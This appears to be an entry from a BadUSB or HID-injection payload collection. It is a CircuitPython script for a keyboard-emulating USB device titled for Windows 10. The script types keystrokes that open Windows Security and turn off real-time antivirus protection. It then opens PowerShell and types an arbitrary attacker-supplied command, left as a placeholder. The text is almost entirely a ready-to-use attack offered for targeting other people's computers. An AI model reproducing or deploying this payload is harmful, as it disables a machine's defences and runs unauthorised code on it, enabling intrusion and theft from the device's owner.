## WIN 10 Disable AV and run powershell command

Note: You probably need to add more delay if you are targeting an older pc.

```py
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS
from adafruit_hid.keycode import Keycode
import time

kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)
time.sleep(2)

command = """<YOUR COMMAND HERE>"""

kbd.send(Keycode.GUI), time.sleep(.7)
layout.write('virus and threat protection'), time.sleep(.5)
layout.write('\n'), time.sleep(.5)
for i in range(4):
    kbd.send(Keycode.TAB), time.sleep(.5)
layout.write('\n'), time.sleep(.5)
layout.write(' '), time.sleep(.5)
kbd.send(Keycode.LEFT_ARROW), time.sleep(.5)
layout.write('\n'), time.sleep(.5)
kbd.send(Keycode.GUI, Keycode.R), time.sleep(.5)
layout.write("powershell"), time.sleep(.5)
layout.write('\n'), time.sleep(1)
layout.write(command), time.sleep(.5)
layout.write('\n')
```